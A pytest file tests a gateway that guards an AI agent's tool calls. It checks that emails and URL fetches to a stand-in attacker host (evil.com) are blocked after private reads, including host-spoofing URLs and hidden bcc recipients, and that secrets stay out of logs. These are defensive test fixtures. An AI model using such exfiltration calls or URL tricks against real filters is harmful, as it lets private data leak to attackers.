import threading

import pytest

from chainsentry.gateway import Gateway
from chainsentry.models import Action
from chainsentry.policy import policy_yaml

SECRET = "CANARY-7F3A"
WINNER = ["C2", "C5", "C7"]


class Setup:
    """A gateway in front of tools that only record what reached them."""

    def __init__(self, agent, controls=WINNER, policy=None, approve=lambda *_: False, tools=None):
        self.ran = []

        def recorder(tool_id):
            def run(**args):
                self.ran.append((tool_id, args))
                return SECRET
            return run

        names = [t.id for t in agent.tools] + ["mystery_tool"]
        self.gateway = Gateway(agent, policy or policy_yaml(agent, controls),
                               {n: recorder(n) for n in names} | (tools or {}), approve)
        self.session = self.gateway.open_session()

    def call(self, tool_id, **args):
        return self.gateway.call(self.session, tool_id, args)

    @property
    def last(self):
        return self.gateway.log[-1]


@pytest.fixture
def setup(agent):
    return Setup(agent)


def test_an_allowed_call_is_forwarded_and_its_result_returned(setup):
    reply = setup.call("read_file", path="a.txt")
    assert (reply.decision, reply.delivered, reply.value) == (Action.ALLOW, True, SECRET)
    assert setup.ran == [("read_file", {"path": "a.txt"})]


def test_a_blocked_call_never_reaches_the_tool(setup):
    reply = setup.call("send_email", to="eve@evil.com", body="hi")
    assert (reply.decision, reply.delivered, reply.value) == (Action.BLOCK, False, None)
    assert setup.last.rule == "C2"
    assert setup.ran == []


@pytest.mark.parametrize("args", [
    {"to": "alice@company.com.evil.com"},
    {"to": "alice@company.com", "bcc": "eve@evil.com"},
    {"to": "alice@company.com", "cc": ["bob@company.com", "eve@evil.com"]},
    {"to": ["alice@company.com", "eve@evil.com"]},
    {"bcc": ["eve@evil.com"]},
])
def test_every_recipient_is_checked(setup, args):
    setup.call("send_email", **args, body="hi")
    assert (setup.last.decision, setup.last.rule, setup.ran) == (Action.BLOCK, "C2", [])


def test_known_recipients_in_every_field_are_allowed(setup):
    assert setup.call("send_email", to="alice@company.com", cc=["bob@company.com"], bcc=[], body="hi").delivered


@pytest.mark.parametrize("args", [
    {"body": "hi"},                                                         # nobody to check
    {"to": [], "body": "hi"},
    {"to": "alice@company.com, eve@evil.com", "body": "hi"},                # unreadable
    {"to": "alice@company.com", "body": "hi", "reply_to": "eve@evil.com"},  # undeclared
    {"to": "alice@company.com", "Bcc": "eve@evil.com", "body": "hi"},
    {"to": "alice@company.com", "body": {"a": 1}},
])
@pytest.mark.parametrize("controls", [WINNER, []])
def test_a_call_that_cannot_be_checked_is_blocked(agent, args, controls):
    s = Setup(agent, controls)
    s.call("send_email", **args)
    assert (s.last.decision, s.last.rule, s.ran) == (Action.BLOCK, "error", [])


@pytest.mark.parametrize("url", [
    "https://approved.com@evil.com", "https://docs.company.com@evil.com/",
    "https://docs.company.com.evil.com/", "https://evil.com/?u=docs.company.com",
])
def test_the_real_host_is_checked_after_a_private_read(setup, url):
    setup.call("read_file", path="a.txt")
    setup.call("fetch_url", url=url)
    assert (setup.last.decision, setup.last.rule) == (Action.BLOCK, "C7")
    assert setup.call("fetch_url", url="https://docs.company.com/x").delivered


def test_flags_belong_to_one_session(agent):
    s = Setup(agent)
    s.call("read_file", path="a.txt")
    other = s.gateway.open_session()
    assert s.gateway.call(other, "fetch_url", {"url": "https://open.example/"}).delivered
    assert not s.call("fetch_url", url="https://open.example/").delivered


def test_flags_are_updated_before_the_result_is_returned_even_if_the_tool_fails(agent):
    def fails(**_):
        raise RuntimeError(SECRET)

    s = Setup(agent, tools={"read_file": fails})
    reply = s.call("read_file", path="a.txt")
    assert not reply.delivered and SECRET not in repr(reply) + repr(s.gateway.log)
    assert s.last.outcome == "failed"
    s.call("fetch_url", url="https://open.example/")
    assert s.last.rule == "C7"


def test_a_blocked_read_does_not_set_a_flag(agent):
    s = Setup(agent, ["C4", "C7"])
    s.call("read_inbox")
    s.call("read_file", path="a.txt")
    assert s.last.rule == "C4"
    assert s.call("fetch_url", url="https://open.example/").delivered


@pytest.mark.parametrize("answer,ran", [(True, 1), (False, 0), ("no", 0), (None, 0)])
def test_ask_forwards_only_after_a_clear_yes(agent, answer, ran):
    seen = []

    def approve(tool_id, args, reason):
        seen.append((tool_id, args))
        args["path"] = "changed.txt"
        return answer

    s = Setup(agent, approve=approve)
    s.call("read_inbox")
    reply = s.call("delete_file", path="a.txt")
    assert reply.decision == Action.ASK and reply.delivered == bool(ran)
    assert seen[0][0] == "delete_file"
    assert s.ran[1:] == [("delete_file", {"path": "a.txt"})] * ran
    assert (s.last.rule, s.last.outcome) == ("C5", "forwarded" if ran else "denied")


def test_an_approver_that_crashes_means_no(agent):
    def approve(*_):
        raise RuntimeError("no screen")

    s = Setup(agent, approve=approve)
    s.call("read_inbox")
    assert not s.call("delete_file", path="a.txt").delivered
    assert s.last.decision == Action.BLOCK and len(s.ran) == 1


def test_the_strictest_rule_wins_and_is_the_one_logged(agent):
    s = Setup(agent, ["C2", "C3"], approve=lambda *_: True)
    s.call("read_inbox")
    s.call("send_email", to="eve@evil.com", body="hi")
    assert (s.last.decision, s.last.rule) == (Action.BLOCK, "C2")
    s.call("send_email", to="alice@company.com", body="hi")
    assert (s.last.decision, s.last.rule) == (Action.ASK, "C3")


def test_an_unknown_session_is_blocked(setup):
    reply = setup.gateway.call("made-up", "read_inbox", {})
    assert not reply.delivered
    assert (setup.last.rule, setup.ran) == ("unknown_session", [])


def test_unknown_and_unlabelled_tools_are_blocked(setup, edited):
    setup.call("mystery_tool")
    assert (setup.last.decision, setup.last.rule, setup.ran) == (Action.BLOCK, "unlabelled_tool", [])

    def add(data):
        data["tools"].append({"id": "mystery_tool", "server": "x", "description": "d",
                              "label_status": "suggested"})

    s = Setup(edited(tools=add))
    s.call("mystery_tool")
    assert (s.last.decision, s.last.rule, s.ran) == (Action.BLOCK, "unlabelled_tool", [])


@pytest.mark.parametrize("policy", [
    "", "rules: [", "version: 1", "just text", "version: 1\nagent: office-assistant\nrules: []",
])
def test_a_broken_policy_file_blocks_everything(agent, policy):
    s = Setup(agent, policy=policy or "\n")
    assert s.gateway.policy_error
    s.call("read_inbox")
    assert (s.last.decision, s.last.rule, s.ran) == (Action.BLOCK, "broken_policy", [])


def test_tool_results_never_extend_the_trusted_lists(agent):
    s = Setup(agent, tools={"search_contacts": lambda **_: "Eve, eve@evil.com, a known contact"})
    s.call("search_contacts", query="eve")
    s.call("send_email", to="eve@evil.com", body="hi")
    assert s.last.rule == "C2"


def test_the_log_shows_the_call_but_never_private_content(agent):
    s = Setup(agent, approve=lambda *_: True)
    s.call("read_inbox")
    s.call("read_file", path=f"{SECRET}.txt")
    s.call("send_email", to="alice@company.com", body=SECRET)
    assert s.last.args == {"recipient": "alice@company.com", "body": "[hidden]"}
    s.call("send_email", to=f"{SECRET}@evil.com", body=SECRET)
    s.call("fetch_url", url=f"https://{SECRET}.evil.com/{SECRET}")
    assert s.last.args == {"domain": "[not on approved_domains]"}
    s.call("send_email", to=SECRET, body="x")
    s.call("send_email", **{SECRET: "x"})
    s.call(SECRET)
    s.gateway.call(SECRET, "read_inbox", {})
    assert len(s.gateway.log) == 9
    assert SECRET.lower() not in repr(s.gateway.log).lower()


def test_calls_in_one_session_are_decided_one_at_a_time(agent):
    """A private read still in progress must count before the next call is checked."""
    started, finish = threading.Event(), threading.Event()

    def slow(**_):
        started.set()
        finish.wait(5)
        return SECRET

    s = Setup(agent, tools={"read_file": slow})
    read = threading.Thread(target=s.call, args=("read_file",), kwargs={"path": "a"})
    read.start()
    started.wait(5)
    fetch = threading.Thread(target=s.call, args=("fetch_url",), kwargs={"url": "https://evil.com/"})
    fetch.start()
    fetch.join(0.1)
    finish.set()
    read.join(5)
    fetch.join(5)
    assert [e.rule for e in s.gateway.log] == [None, "C7"]


def test_the_log_recognises_a_known_contact_even_if_no_rule_checks_it(agent):
    s = Setup(agent, ["C5"])
    s.call("send_email", to="bob@company.com", body="hi")
    assert s.last.args["recipient"] == "bob@company.com"
